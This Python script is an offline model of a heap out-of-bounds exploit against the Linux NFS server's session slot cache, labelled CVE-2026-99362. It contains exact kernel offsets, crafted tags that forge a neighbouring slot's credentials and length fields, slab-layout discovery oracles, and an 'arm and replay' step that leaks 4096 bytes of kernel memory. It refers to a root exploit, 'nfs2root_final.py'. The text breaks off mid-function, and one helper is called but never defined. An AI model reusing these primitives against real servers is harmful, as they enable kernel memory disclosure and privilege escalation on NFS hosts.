#!/usr/bin/env python3
"""discover_agent.py -- model-checked spec of the nfsd4_slot OOB "marker discovery"
protocol (CVE-2026-99362, Debian 5.10.0-46-cloud-amd64).

Offline: no VM, no socket, no tracked-file edit.  Sources, all quoted in the
constants below:

  * DWARF of nfsd.ko: struct nfsd4_slot (sl_data@0x47), svc_cred, group_info,
    nfsd4_compoundres (opcnt@0x24), nfsd4_compound_state (slot@0x2f8,
    data_offset@0x300, status@0x314), xdr_buf (len@0x40);
  * disassembly: nfsd4_sequence (0x35d60), nfsd4_sequence_done (0x36460, with
    nfsd4_store_cache_entry / nfsd4_replay_cache_entry / nfsd4_enc_sequence_replay
    inlined), nfsd4_encode_operation (0x2d240), nfsd4_proc_compound (0x24630);
  * the lab's kcore truth table (experiments/inst1-perm-layout.log) used as the
    acceptance test for the 64-byte byte map.

usage: python3 experiments/discover_agent.py [--perms 500] [--n84 200] [--json]
"""
import argparse
import collections
import json
import random
import struct

# ---------------------------------------------------------------------------
# FACTS
# ---------------------------------------------------------------------------
SLOT_SIZE      = 96          # kmalloc-96; 42 objects / order-0 page
PER_PAGE       = 42
OBJ_STRIDE     = 0x60
PAGE_SLACK_OFF = PER_PAGE * OBJ_STRIDE        # 0xFC0
PAGE_SLACK_LEN = 0x1000 - PAGE_SLACK_OFF      # 0x40
SL_DATA_OFF    = 0x47
SLOT_TAIL      = SLOT_SIZE - SL_DATA_OFF      # 25 bytes of w before Succ(w)
FREEPTR_OFF    = 0x30        # SLUB: ALIGN_DOWN(object_size/2,8) = 48

CR_UID, CR_GID, CR_GI, CR_FLAVOR = 0x08, 0x0C, 0x10, 0x18
CR_RAW, CR_PRINC, CR_TARG, CR_GSS = 0x20, 0x28, 0x30, 0x38

FLAG_INUSE, FLAG_CACHETHIS, FLAG_INIT, FLAG_CACHED = 0x01, 0x02, 0x04, 0x08
FLAG_ARMED = FLAG_CACHETHIS | FLAG_INIT | FLAG_CACHED           # 0x0E

NFS_OK              = 0
NFSErr_SERVERFAULT   = 10006
NFSErr_JUKEBOX       = 10008
NFSErr_MISORDERED    = 10063
NFSErr_REP_TOO_BIG   = 10066
NFSErr_TOO_BIG_CACHE = 10073
NFSErr_FALSE_RETRY   = 10076
NFSErr_REPLAY_CACHE  = 11002      # nfsd-internal, never on the wire

MAXRESP_CACHED      = 100
RQ_AUTH_SLACK       = 0          # svcauth.c:79; AUTH_NULL leaves it 0
NFSD_MIN_HDR_SEQ_SZ = 24 + 12 + 44
SLOT_BYTES          = MAXRESP_CACHED - NFSD_MIN_HDR_SEQ_SZ + 72      # 92
SEQ_BODY            = 36         # 16 sessionid + 5*4

# buf->len when nfsd4_sequence() calls xdr_restrict_buflen(): 20 hdr + 4 status
# + 4 taglen + L tag + 4 opcnt == 36+L.   (proc_compound reserves 4 for the
# compound status, then 8+taglen.)  After the restriction only
# maxresp_cached-(36+L) bytes remain in the fragment.
def align4(n):
    return (n + 3) & ~3

L_CLEAN_MAX     = MAXRESP_CACHED - RQ_AUTH_SLACK - 8 - SEQ_BODY - 36  # 20
L_REGIME2_MAX   = MAXRESP_CACHED - RQ_AUTH_SLACK - 8 - 36             # 56
L_MARK_MIN      = L_CLEAN_MAX + 1                                     # 21
L_MARK_FREEPTR_SAFE_MAX = 28        # 19+align4(L) <= 0x30
L_MAX_TAG       = 128
ARM_DATALEN     = 4096

GROUP_INFO_RO = 0xFFFFFE0000000008       # cpu_entry_area; ngroups@+4 == 0
GI_NULL       = 0xFFFF888000000000       # groups_alloc(0): ngroups == 0
GI_TABLE      = {GI_NULL: (), GROUP_INFO_RO: ()}
_gi_next = [GI_NULL + 0x40]


def gi_alloc(gids):
    a = _gi_next[0]
    _gi_next[0] += 0x40
    GI_TABLE[a] = tuple(gids)
    return a


def gi_key(addr):
    return GI_TABLE.get(addr, ("raw", addr))


# ---------------------------------------------------------------------------
# 1. The write: which reply bytes reach the neighbour, for which tag length
# ---------------------------------------------------------------------------
def oob_prefix(L, tag, xid=0x5A5A0001):
    """Reply bytes copied by nfsd4_store_cache_entry for tag length L.

    Returns (bytes, regime) where regime is
      0 -- L <= 20   : the SEQUENCE encodes; data_offset is set; datalen = 0,
                       NOTHING is copied (this is why L=0 is not a primitive);
      2 -- 21..56    : reserve(SEQ_BODY) fails -> nfserr_resource ->
                       xdr_truncate_encode(post_err_offset = 44+L); the last
                       8 bytes are the failed op's (opnum=53, status=10073);
      3 -- >= 57     : xdr_reserve_space(8) for the op header itself fails
                       (WARN_ON_ONCE) -> buf->len stays 36+L, data_offset stays
                       0, the reply carries no op at all.
    """
    assert len(tag) == L
    A = align4(L)                # xdr_reserve_space rounds 8+L up to a word
    start = 36 + A
    if L <= L_CLEAN_MAX:
        return b"", 0
    prefix = (struct.pack(">IIIIII", xid, 1, 0, 0, 0, 0)     # 24 hdr
              + struct.pack(">I", 0)                        # compound status
              + struct.pack(">I", L)                        # taglen (not padded)
              + tag + b"\x00" * (-L % 4)                     # tag + pad
              + struct.pack(">I", 1))                       # opcnt
    if start + 8 > MAXRESP_CACHED - RQ_AUTH_SLACK:
        return prefix, 3
    return prefix + struct.pack(">I", 53) + struct.pack(">I", NFSErr_TOO_BIG_CACHE), 2


def write_map(L, tag=None):
    """{obj: {off: byte}} plus the payload; obj 0 = writer w (base w+0x47),
    1 = Succ(w) (base w+0x60), 2 = Succ(Succ(w))."""
    if tag is None:
        tag = bytes((0xA0 + i) & 0xFF for i in range(L))
    payload, regime = oob_prefix(L, tag)
    out = {}
    for i, b in enumerate(payload):
        obj, off = divmod(SL_DATA_OFF + i, OBJ_STRIDE)
        out.setdefault(obj, {})[off] = b
    return payload, out, regime


FIELD = {0x00: "sl_seqid", 0x04: "sl_status", 0x08: "cr_uid", 0x0C: "cr_gid",
         0x10: "cr_group_info", 0x18: "cr_flavor", 0x20: "cr_raw_principal",
         0x28: "cr_principal", 0x30: "cr_targ_princ", 0x38: "cr_gss_mech",
         0x40: "sl_datalen", 0x44: "sl_opcnt", 0x46: "sl_flags",
         0x47: "sl_data[]"}


def check_maps():
    """Every safety claim the spec makes, asserted from the layout."""
    f = {}
    # --- the task's hypothetical L=0 map (36-byte copy) --------------------
    hypothetical = {}
    for i in range(36):
        obj, off = divmod(SL_DATA_OFF + i, OBJ_STRIDE)
        hypothetical.setdefault(obj, {})[off] = 1
    f["L0_hypothetical_succ_offsets"] = sorted(hypothetical[1])
    assert sorted(hypothetical[1]) == list(range(0x0B))

    # --- reality ----------------------------------------------------------
    for L in range(0, L_CLEAN_MAX + 1):
        p, m, r = write_map(L)
        assert p == b"" and r == 0, L
    f["L_clean_max"] = L_CLEAN_MAX

    p21, m21, r21 = write_map(21)
    assert r21 == 2 and len(p21) == 68 and max(m21[1]) == 0x2A
    f["L21"] = dict(payload=len(p21), regime=r21, succ_bytes=len(m21[1]),
                    succ_max="0x%02x" % max(m21[1]),
                    touches_freeptr=0x30 in m21[1])
    # 21..28 (align4 <= 28) never reach the SLUB freepointer at 0x30
    for L in range(21, 29):
        _, m, _ = write_map(L)
        assert 0x30 not in m[1], L
    f["freeptr_safe_mark_range"] = [21, 28]
    p29, m29, r29 = write_map(29)
    assert r29 == 2 and len(p29) == 76 and 0x30 in m29[1]
    f["L29_touches_freeptr"] = dict(payload=len(p29),
                                    succ_max="0x%02x" % max(m29[1]))

    p56, m56, r56 = write_map(56)
    assert r56 == 2 and len(p56) == 100 and max(m56[1]) == 0x4A
    p57, m57, r57 = write_map(57)
    assert r57 == 3 and len(p57) == 96 and max(m57[1]) == 0x46
    p64, m64, r64 = write_map(64)
    assert r64 == 3 and len(p64) == 100 and max(m64[1]) == 0x4A
    for o in (0x30, 0x38, 0x40, 0x44, 0x46):
        assert o in m64[1]
    f["L64"] = dict(payload=100, succ_bytes=75, succ_max="0x4a",
                    touches_freeptr=True, touches_gss_mech=True,
                    touches_datalen_flags=True)
    # acceptance test against the lab's kcore truth table
    # (experiments/inst1-perm-layout.log): a 64-byte tag 0xA0..0xDF must
    # produce exactly these neighbour fields.
    _, mlab, _ = write_map(64)
    got = dict(status="%#x" % struct.unpack("<I", bytes(mlab[1][o] for o in range(4, 8)))[0],
               datalen=struct.unpack("<I", bytes(mlab[1][o] for o in range(0x40, 0x44)))[0],
               opcnt=struct.unpack("<H", bytes(mlab[1][o] for o in range(0x44, 0x46)))[0],
               flags="%#x" % mlab[1][0x46])
    assert got == dict(status="0xa0400000", datalen=3705395929, opcnt=57053,
                       flags="0xdf"), got
    f["lab_acceptance_L64"] = got

    # envelope: one neighbour only (19+align4(L) <= 96)
    assert max(write_map(84)[1][1]) == 0x5E and 2 not in write_map(84)[1]
    assert 2 in write_map(85)[1]
    assert max(write_map(128)[1][2]) == 0x2A
    f["one_neighbour_max_L"] = 84
    f["L128_reaches_succ2_max_off"] = "0x2a"
    return f


def dump_hypothetical_L0():
    """The map the task asked for at L=0, had a 36-byte copy happened."""
    print("\nTASK'S L=0 MAP -- hypothetical (36 B copy); NOT REACHABLE")
    payload = struct.pack(">IIIIII", 0x5A5A0001, 1, 0, 0, 0, 0) \
        + struct.pack(">I", 0) + struct.pack(">I", 0) + struct.pack(">I", 1)
    for i, b in enumerate(payload):
        obj, off = divmod(SL_DATA_OFF + i, OBJ_STRIDE)
        if obj == 0:
            continue
        print("  Succ+0x%02X  %-18s %02x   payload[%d]"
              % (off, FIELD.get(off, "-"), b, 25 + off))
    print("  => 11 B: sl_seqid=0, sl_status=0, cr_uid=0x00010000|orig>>24<<24")
    print("     stops at 0x0A: no cr_gid, no gi, no 0x30, no 0x38, no 0x40/0x46")
    print("     L<=20 makes the SEQUENCE encode fully, so this copy never happens")


def dump_map(L, title, tag=None):
    payload, m, regime = write_map(L, tag)
    print("\n%s  (L=%d, regime %d, cached=%d B, neighbour=%d B)"
          % (title, L, regime, len(payload), len(m.get(1, {}))))
    if regime == 0:
        print("  no write: data_offset is set and sl_datalen == 0")
        return
    for obj in sorted(m):
        if obj > 1:
            continue
        for off in sorted(m[obj]):
            if obj == 0:
                dest, field = "w+0x%02X" % (SL_DATA_OFF + off), "sl_data[]"
                origin = "reply[%d]" % (SL_DATA_OFF + off)
            else:
                dest = "Succ+0x%02X" % off
                field = FIELD.get(off, "-")
                pidx = 25 + off
                if 32 <= pidx < 32 + L:
                    origin = "tag[%d]" % (pidx - 32)
                elif pidx < 32:
                    origin = "hdr/status/taglen"
                elif pidx < 32 + L + 4:
                    origin = "opcnt"
                elif regime == 2:
                    origin = "opnum/status"
                else:
                    origin = "?"
            if obj == 0 and off > 0x42:
                continue
            print("  %-11s %-18s %02x   %s" % (dest, field, m[obj][off], origin))


# ---------------------------------------------------------------------------
# 2. Memory model
# ---------------------------------------------------------------------------
class Obj:
    __slots__ = ("addr", "kind", "raw", "tag")

    def __init__(self, addr, kind, tag=None):
        self.addr, self.kind, self.tag = addr, kind, tag
        self.raw = bytearray(SLOT_SIZE)

    def u32(self, o): return struct.unpack_from("<I", self.raw, o)[0]
    def u16(self, o): return struct.unpack_from("<H", self.raw, o)[0]
    def u64(self, o): return struct.unpack_from("<Q", self.raw, o)[0]

    @property
    def seqid(self): return self.u32(0x00)
    @seqid.setter
    def seqid(self, v): struct.pack_into("<I", self.raw, 0x00, v & 0xFFFFFFFF)

    @property
    def status(self): return self.u32(0x04)
    @status.setter
    def status(self, v): struct.pack_into("<I", self.raw, 0x04, v & 0xFFFFFFFF)

    @property
    def datalen(self): return self.u32(0x40)
    @datalen.setter
    def datalen(self, v): struct.pack_into("<I", self.raw, 0x40, v & 0xFFFFFFFF)

    @property
    def opcnt(self): return self.u16(0x44)
    @opcnt.setter
    def opcnt(self, v): struct.pack_into("<H", self.raw, 0x44, v & 0xFFFF)

    @property
    def flags(self): return self.raw[0x46]
    @flags.setter
    def flags(self, v): self.raw[0x46] = v & 0xFF

    def cred(self):
        return (self.u32(CR_UID), self.u32(CR_GID), self.u64(CR_GI),
                self.u32(CR_FLAVOR), self.u64(CR_PRINC))

    def set_cred(self, c):
        struct.pack_into("<I", self.raw, CR_UID, c[0])
        struct.pack_into("<I", self.raw, CR_GID, c[1])
        struct.pack_into("<Q", self.raw, CR_GI, c[2])
        struct.pack_into("<I", self.raw, CR_FLAVOR, c[3])
        struct.pack_into("<Q", self.raw, CR_PRINC, c[4])

    def free_ptrs(self):
        """Exactly what free_svc_cred() consumes (disasm 0x3650b..0x3653c)."""
        return {hex(o): self.u64(o) for o in (CR_GI, CR_RAW, CR_PRINC, CR_TARG, CR_GSS)}


class Slab:
    def __init__(self, rng):
        self.rng, self.objs, self.pages, self.slack = rng, {}, [], {}
        self.spill = {}          # bytes written into pages we did not model
        self._next = 0xFFFF888000000000

    def new_page(self):
        base = self._next
        self._next += 0x1000
        order = list(range(PER_PAGE))
        self.rng.shuffle(order)                          # SLAB_FREELIST_RANDOM
        self.pages.append([base, [None] * PER_PAGE, order])
        self.slack[base] = bytearray(PAGE_SLACK_LEN)
        return self.pages[-1]

    def alloc(self, kind, tag=None):
        while not self.pages or not self.pages[-1][2]:
            self.new_page()
        base, objs, order = self.pages[-1]
        k = order.pop(0)
        o = Obj(base + k * OBJ_STRIDE, kind, tag)
        if kind == "free":                               # SLUB stores the next
            struct.pack_into("<Q", o.raw, FREEPTR_OFF,    # pointer at +0x30
                             self.rng.getrandbits(64))
        objs[k] = o
        self.objs[o.addr] = o
        return o

    def write_abs(self, addr, data):
        for b in data:
            pg, off = addr & ~0xFFF, addr & 0xFFF
            if off < PAGE_SLACK_OFF:
                o = self.objs.get(pg + (off // OBJ_STRIDE) * OBJ_STRIDE)
                if o is not None:
                    o.raw[off % OBJ_STRIDE] = b
                else:
                    self.spill[addr] = b          # page not modelled
            elif pg in self.slack:
                self.slack[pg][off - PAGE_SLACK_OFF] = b
            else:
                self.spill[addr] = b
            addr += 1

    def read_abs(self, addr, n):
        out = bytearray()
        for a in range(addr, addr + n):
            pg, off = a & ~0xFFF, a & 0xFFF
            if off < PAGE_SLACK_OFF:
                o = self.objs.get(pg + (off // OBJ_STRIDE) * OBJ_STRIDE)
                out.append(o.raw[off % OBJ_STRIDE] if o else 0)
            else:
                out.append(self.slack[pg][off - PAGE_SLACK_OFF])
        return bytes(out)


# ---------------------------------------------------------------------------
# 3. Server model (compiled semantics)
# ---------------------------------------------------------------------------
def same_creds(a, b):
    if (a[3] > 1) != (b[3] > 1):            # is_gss_cred
        return False
    if a[0] != b[0] or a[1] != b[1]:        # uid, gid
        return False
    if gi_key(a[2]) != gi_key(b[2]):        # groups_equal: ngroups + gids
        return False
    return a[4] == b[4]                     # cr_principal; NULL == NULL


class Reply:
    __slots__ = ("code", "data", "opcnt")

    def __init__(self, code, data=None, opcnt=0):
        self.code, self.data, self.opcnt = code, data, opcnt

    def __repr__(self):
        return "Reply(%s,%s)" % (self.code, None if self.data is None else len(self.data))


def check_slot_seqid(seqid, slot, inuse):
    if inuse:
        return NFSErr_JUKEBOX if seqid == slot.seqid else NFSErr_MISORDERED
    if seqid == (slot.seqid + 1) & 0xFFFFFFFF:
        return "FRESH"
    if seqid == slot.seqid:
        return "REPLAY"
    return NFSErr_MISORDERED


class Server:
    def __init__(self, slab, nslots, uid0=5000, uid_step=1):
        self.slab, self.n = slab, nslots
        self.slots = [None] * nslots
        for o in slab.objs.values():
            if o.kind == "slot":
                self.slots[o.tag] = o
        assert all(x is not None for x in self.slots)
        self.uid_of, self.gi_of = [], []
        for i in range(nslots):
            self.uid_of.append((uid0 + i * uid_step) & 0xFFFFFFFF)
            self.gi_of.append(gi_alloc([7000 + 14 * i + k for k in range(14)]))
        self.req, self.xid = 0, 0x5A5A0000

    def cred_for(self, i):
        return (self.uid_of[i], 0, self.gi_of[i], 1, 0)

    @staticmethod
    def auth_null():
        return (0xFFFFFFFF, 0xFFFFFFFF, GI_NULL, 0, 0)

    def succ(self, obj):
        return self.slab.objs.get(obj.addr + OBJ_STRIDE)

    def request(self, slot, seqid, cachethis, cred, L=0, tag=b"", opcnt=1):
        self.req += 1
        self.xid = (self.xid + 1) & 0xFFFFFFFF
        st = check_slot_seqid(seqid, slot, bool(slot.flags & FLAG_INUSE))
        if st == "REPLAY":
            if not (slot.flags & FLAG_INIT):
                return Reply(NFSErr_MISORDERED)
            if bool(slot.flags & FLAG_CACHETHIS) != bool(cachethis):
                return Reply(NFSErr_MISORDERED)
            if slot.opcnt < opcnt and slot.status == 0:
                return Reply(NFSErr_MISORDERED)
            if slot.opcnt > opcnt:
                return Reply(NFSErr_MISORDERED)
            if not same_creds(cred, slot.cred()):
                return Reply(NFSErr_MISORDERED)
            if not (slot.flags & FLAG_CACHED):
                return Reply(NFSErr_FALSE_RETRY, None, 1)      # solo SEQUENCE
            n = slot.datalen
            data = bytes(slot.raw[SL_DATA_OFF:SL_DATA_OFF + n])
            if n > SLOT_TAIL:
                data += self.slab.read_abs(slot.addr + SLOT_SIZE, n - SLOT_TAIL)
            return Reply(slot.status, data, slot.opcnt)
        if st != "FRESH":
            return Reply(st)
        slot.seqid = seqid
        slot.flags |= FLAG_INUSE
        if cachethis:
            slot.flags |= FLAG_CACHETHIS
        else:
            slot.flags &= ~FLAG_CACHETHIS
        slot.flags |= FLAG_INIT
        slot.opcnt = 1
        slot.status = 0
        slot.set_cred(cred)
        if not (slot.flags & FLAG_CACHETHIS):
            slot.flags &= ~FLAG_CACHED
            slot.flags &= ~FLAG_INUSE
            return Reply(NFS_OK, None, 1)
        slot.flags |= FLAG_CACHED
        payload, regime = oob_prefix(L, tag)
        if regime == 0:
            slot.datalen = 0
            slot.flags &= ~FLAG_INUSE
            return Reply(NFS_OK, ("cached", 0, 0), 1)
        else:
            slot.datalen = len(payload)
            self.slab.write_abs(slot.addr + SL_DATA_OFF, payload)
        slot.flags &= ~FLAG_INUSE
        return Reply(NFS_OK, ("oob", len(payload), regime), 1)

    def prime(self, i, cachethis=0, seqid=1):
        return self.request(self.slots[i], seqid, cachethis, self.cred_for(i))

    def write(self, w, L, tag, cred=None):
        s = self.slots[w]
        return self.request(s, (s.seqid + 1) & 0xFFFFFFFF, 1,
                            cred if cred is not None else self.auth_null(),
                            L=L, tag=tag)

    def probe(self, i, seqid, cachethis=0, cred=None):
        return self.request(self.slots[i], seqid, cachethis,
                            cred if cred is not None else self.cred_for(i))


# ---------------------------------------------------------------------------
# 4. Tags
# ---------------------------------------------------------------------------
def neig_tag(L, fields):
    """Build an L-byte tag from {neighbour offset: (fmt, value)}; tag[i] lands
    at Succ+7+i, i.e. neighbour offset f is tag[f-7] (measured)."""
    t = bytearray(L)
    for f, (fmt, v) in fields.items():
        assert 7 <= f < 7 + L, hex(f)
        struct.pack_into(fmt, t, f - 7, v)
    return bytes(t)


def mark_tag(L, datalen=0, flags=FLAG_INIT):
    """Discovery mark.

    L <= 28: only the cred head (uid/gid/gi/flavor) is forgeable; 0x20..0x2F
    falls in the truncated op header, so cr_raw_principal/cr_principal become
    garbage and same_creds() can no longer match -> Oracle A only.  The write
    stops before the SLUB freepointer at 0x30.

    L >= 64: the whole header is tag-controlled -> every cred pointer is
    written (principals 0, gi=GROUP_INFO_RO), flags and datalen chosen.  This is
    the only mark that keeps same_creds() satisfiable (Oracle B).
    """
    f = {CR_UID: ("<I", 0xFFFFFFFF), CR_GID: ("<I", 0xFFFFFFFF),
         CR_GI: ("<Q", GROUP_INFO_RO), CR_FLAVOR: ("<I", 0),
         CR_RAW: ("<Q", 0), CR_PRINC: ("<Q", 0), CR_TARG: ("<Q", 0),
         CR_GSS: ("<Q", 0)}
    if L >= 64:
        f[0x40] = ("<I", datalen)
        f[0x44] = ("<H", 1)
        f[0x46] = ("<B", flags)
    size = {"<I": 4, "<Q": 8, "<H": 2, "<B": 1}
    return neig_tag(L, {k: v for k, v in f.items()
                        if 7 <= k and k - 7 + size[v[0]] <= L})


def arm_tag(datalen=ARM_DATALEN, gi=GROUP_INFO_RO):
    """corrupt_tag(4096) of nfs2root_final.py, expressed in neighbour offsets."""
    return neig_tag(64, {CR_UID: ("<I", 0xFFFFFFFF), CR_GID: ("<I", 0xFFFFFFFF),
                         CR_GI: ("<Q", gi), 0x40: ("<I", datalen),
                         0x44: ("<H", 1), 0x46: ("<B", FLAG_ARMED)})


# ---------------------------------------------------------------------------
# 5. Layouts and discovery
# ---------------------------------------------------------------------------
def layout_full(rng, nslots):
    slab = Slab(rng)
    for i in range(nslots):
        slab.alloc("slot", i)
    return slab


def layout_shared(rng, nslots, ours_p):
    slab = Slab(rng)
    placed = 0
    while placed < nslots:
        if rng.random() < ours_p:
            slab.alloc("slot", placed)
            placed += 1
        else:
            slab.alloc(rng.choice(("foreign", "free")))
    return slab


def succ_truth(srv):
    out = {}
    for i, o in enumerate(srv.slots):
        t = srv.succ(o)
        out[i] = t.tag if (t is not None and t.kind == "slot") else None
    return out


class Cnt:
    def __init__(self):
        self.req = self.writes = self.probes = self.nohit = self.anom = 0

    def w(self, n=1):
        self.req += n
        self.writes += n

    def p(self, n=1):
        self.req += n
        self.probes += n


def prime_all(srv, cnt, cachethis=0):
    for i in range(srv.n):
        srv.prime(i, cachethis=cachethis)
        cnt.w()


MARK_L = 28        # freepointer-safe: 19+28 = 47 <= 0x30


def oracle_a(srv, i, cnt):
    """self-healing oracle: SEQUENCE(seqid=1, cachethis=0, cred_i)
    0        -> sl_seqid was 0 (MARKED); the probe re-primes the slot
    10076    -> primed, replay path reached, nothing cached
    10063    -> seqid>1 (a writer) or cred/flags mismatch (also: a foreign slot)
    10008    -> primed but INUSE."""
    r = srv.probe(i, 1, 0)
    cnt.p()
    return r.code


def oracle_b(srv, i, cnt):
    """task oracle: SEQUENCE(seqid=0, cachethis=0, AUTH_NULL-like cred)
    10076 -> MARKED (cred survived because the tag forged it), 10008 -> marked
    and INUSE, 10063 -> everything else.  Does NOT consume the mark."""
    r = srv.probe(i, 0, 0, cred=srv.auth_null())
    cnt.p()
    return r.code


def discover(srv, cnt, oracle=oracle_a, optimized=True, rng=None):
    rng = rng or random.Random(7)
    hitcode = NFS_OK if oracle is oracle_a else NFSErr_FALSE_RETRY
    succ, assigned, anomalies = {}, set(), []
    for w in range(srv.n):
        srv.write(w, MARK_L, mark_tag(MARK_L))
        cnt.w()
        cands = ([i for i in range(srv.n) if i not in assigned] if optimized
                 else list(range(srv.n)))
        rng.shuffle(cands)
        hit = None
        for i in cands:
            if oracle(srv, i, cnt) == hitcode:
                hit = i
                break
        succ[w] = hit
        if hit is not None:
            assigned.add(hit)
            if oracle is oracle_b:                   # repair the consumed state
                srv.probe(hit, 1, 0)
                cnt.p()
        else:
            cnt.nohit += 1
            stale = [i for i in range(srv.n) if i not in assigned
                     and oracle(srv, i, cnt) == hitcode]
            if stale:
                cnt.anom += 1
                anomalies.append((w, stale))
    return succ, anomalies


def chains(succ, n):
    pred = {t: w for w, t in succ.items() if t is not None}
    out = []
    for h in [i for i in range(n) if i not in pred]:
        run = [h]
        while succ.get(run[-1]) is not None and succ[run[-1]] not in run:
            run.append(succ[run[-1]])
        out.append(run)
    return out


def find_t(succ, n):
    """t = slot at page offset 0xF60, provable iff a Succ-chain has 42 nodes.
    A +0x60 chain cannot cross a page (Succ(0xF60) is the 0x40-byte page slack,
    not an object), so 42 nodes occupy 42*0x60 = 0xFC0 bytes and must start at
    offset 0: the tail is exactly at 41*0x60."""
    for run in chains(succ, n):
        if len(run) == PER_PAGE:
            return run[-1], run
    return None, None


def aimed(srv, t, cnt, oracle=oracle_a):
    hitcode = NFS_OK if oracle is oracle_a else NFSErr_FALSE_RETRY
    for w in range(srv.n):
        srv.write(w, MARK_L, mark_tag(MARK_L))
        cnt.w()
        if oracle(srv, t, cnt) == hitcode:
            return w
    return None


# ---------------------------------------------------------------------------
# 6. Model check
# ---------------------------------------------------------------------------
def run_model_check(perms42, perms84, seed=20261127):
    rng = random.Random(seed)
    res = {}

    stat_res = collections.Counter()
    cov, req_full, req_opt, req_aim = [], [], [], []
    exact = t_ok = leaks = anom = 0
    sample = None
    for p in range(perms42):
        srv = build_session_like(rng, 42)
        truth = succ_truth(srv)
        cov.append(sum(v is not None for v in truth.values()) / 42.0)
        cnt = Cnt()
        prime_all(srv, cnt)
        succ, a = discover(srv, cnt, oracle_a, optimized=False)
        req_full.append(cnt.req)
        anom += len(a)
        exact += all(succ[w] == truth[w] for w in range(42))
        t, run = find_t(succ, 42)
        assert t is not None and len(run) == 42 and truth[t] is None
        assert srv.slots[t].addr & 0xFFF == 0xF60
        t_ok += 1

        srv2 = build_session_like(rng, 42)
        truth2 = succ_truth(srv2)
        cnt2 = Cnt()
        prime_all(srv2, cnt2)
        succ2, _ = discover(srv2, cnt2, oracle_a, optimized=True, rng=random.Random(p))
        assert all(succ2[w] == truth2[w] for w in range(42))
        req_opt.append(cnt2.req)
        t2, _ = find_t(succ2, 42)
        assert t2 == [k for k, v in truth2.items() if v is None][0]
        before = cnt2.req
        w = aimed(srv2, t2, cnt2)
        req_aim.append(cnt2.req - before)
        assert w is not None and truth2[w] == t2

        # arm + replay
        tag = arm_tag()
        r = srv2.write(w, 64, tag)
        cnt2.w()
        assert r.code == NFS_OK and r.data[1] == 100
        rep = srv2.probe(t2, 0, cachethis=1, cred=srv2.auth_null())
        cnt2.p()
        blob = rep.data
        # the replay returns the forged sl_status: taglen's low bytes bleed into
        # 0x04..0x06, so sl_status == L<<16 | tag[0]<<24 (0x00400000 for
        # corrupt_tag).  Not a valid NFS status: parse the reply raw.
        assert rep.code == 0x00400000 and blob is not None and len(blob) == ARM_DATALEN
        mp = oob_prefix(MARK_L, mark_tag(MARK_L))[0]
        assert blob[0:4] == b"\x00\x00\x00\x01"      # numres -> t's sl_data[0..3]
        # t's sl_data[4..24] is either pristine (zeros) or the residue of an
        # earlier mark whose writer was t itself
        assert blob[4:25] in (b"\x00" * 21, mp[4:25])
        stat_res["residue"] += blob[4:25] != b"\x00" * 21
        # blob[25:89] is t's page slack; it is zero unless the page-tail slot was
        # itself a mark writer (its write lands in the slack at 0xFC0)
        assert blob[25:89] in (b"\x00" * 64, mp[25:72] + b"\x00" * 17)
        stat_res["slack_dirty"] += blob[25:89] != b"\x00" * 64
        assert len(blob) - 89 == 4007                # next physical page
        leaks += 1
        if p == 0:
            sample = dict(t=t, t_addr="%#x" % srv.slots[t].addr,
                          chain=len(run), succ=succ,
                          blob_hex=blob[:128].hex(),
                          armed=dict(seqid=srv2.slots[t2].seqid,
                                     status="%#x" % srv2.slots[t2].status,
                                     uid="%#x" % srv2.slots[t2].u32(CR_UID),
                                     gi="%#x" % srv2.slots[t2].u64(CR_GI),
                                     datalen=srv2.slots[t2].datalen,
                                     opcnt=srv2.slots[t2].opcnt,
                                     flags="%#x" % srv2.slots[t2].flags))

    res["full42"] = dict(
        perms=perms42, exact_recovery=exact, t_found=t_ok, leaks_ok=leaks,
        anomalies=anom, coverage_mean=sum(cov) / len(cov),
        coverage_min=min(cov), coverage_max=max(cov),
        req_full_map_mean=sum(req_full) / len(req_full),
        req_full_map_formula=42 * 43,
        req_opt_map_mean=sum(req_opt) / len(req_opt),
        req_aimed_mean=sum(req_aim) / len(req_aim),
        req_aimed_min=min(req_aim), req_aimed_max=max(req_aim),
        residue_runs=stat_res["residue"], slack_dirty_runs=stat_res["slack_dirty"])
    res["sample"] = sample

    ok = an = 0
    req84 = []
    for p in range(perms84):
        srv = build_session_like(rng, 84)
        truth = succ_truth(srv)
        cnt = Cnt()
        prime_all(srv, cnt)
        succ, a = discover(srv, cnt, oracle_a, optimized=True,
                           rng=random.Random(1000 + p))
        req84.append(cnt.req)
        ok += all(succ[w] == truth[w] for w in range(84))
        an += len(a)
        runs = [r for r in chains(succ, 84) if len(r) == PER_PAGE]
        assert len(runs) == 2
        assert all(srv.slots[r[-1]].addr & 0xFFF == 0xF60 for r in runs)
    res["full84"] = dict(perms=perms84, ok=ok, anomalies=an,
                         req_opt_map_mean=sum(req84) / len(req84),
                         req_full_map_formula=84 * 85)

    shared = {}
    for ours_p in (1.00, 0.95, 0.90, 0.85, 0.80):
        c, pt, pf = [], [], []
        for _ in range(120):
            srv = Server(layout_shared(rng, 42, ours_p), 42)
            truth = succ_truth(srv)
            c.append(sum(v is not None for v in truth.values()) / 42.0)
            t, _ = find_t(truth, 42)
            pt.append(1.0 if t is not None else 0.0)
            pf.append(1.0 if t is not None and srv.slots[t].addr & 0xFFF == 0xF60 else 0.0)
        shared["%.2f" % ours_p] = dict(coverage=sum(c) / len(c),
                                       p_t=sum(pt) / len(pt),
                                       p_t_f60=sum(pf) / len(pf))
    res["shared"] = shared

    # ---- adversarial ------------------------------------------------
    adv = {}

    # A1: the task's literal mark (L=0) does nothing
    srv = build_session_like(rng, 42)
    prime_all(srv, Cnt())
    neigh = srv.succ(srv.slots[0])
    before = bytes(neigh.raw)
    r = srv.write(0, 0, b"")
    adv["A1_L0_mark"] = dict(reply=str(r.data), neighbour_changed=bytes(neigh.raw) != before,
                            datalen_writer=srv.slots[0].datalen,
                            verdict="L<=20 caches normally: no primitive")

    # A2: a mark whose Succ(w) is a FREE chunk: freepointer survives for
    # L<=28, is destroyed for L>=29.  Real bytes, modelled freelist pointer.
    def free_chunk_probe(L):
        slab = Slab(random.Random(5))
        base, objs, order = slab.new_page()
        w = Obj(base + 0x120, "slot", 0)          # writer at 0x120
        free = Obj(base + 0x180, "free")          # Succ(w) is a free chunk
        struct.pack_into("<Q", free.raw, FREEPTR_OFF, 0xDEADBEEFCAFEF00D)
        obj = Obj(base + 0x900, "free")
        for o in (w, free, obj):
            slab.objs[o.addr] = o
        before = free.u64(FREEPTR_OFF)
        tag = mark_tag(L) if L > 0 else b""
        payload, regime = oob_prefix(L, tag)
        slab.write_abs(w.addr + SL_DATA_OFF, payload)
        return before, free.u64(FREEPTR_OFF), regime, len(payload)

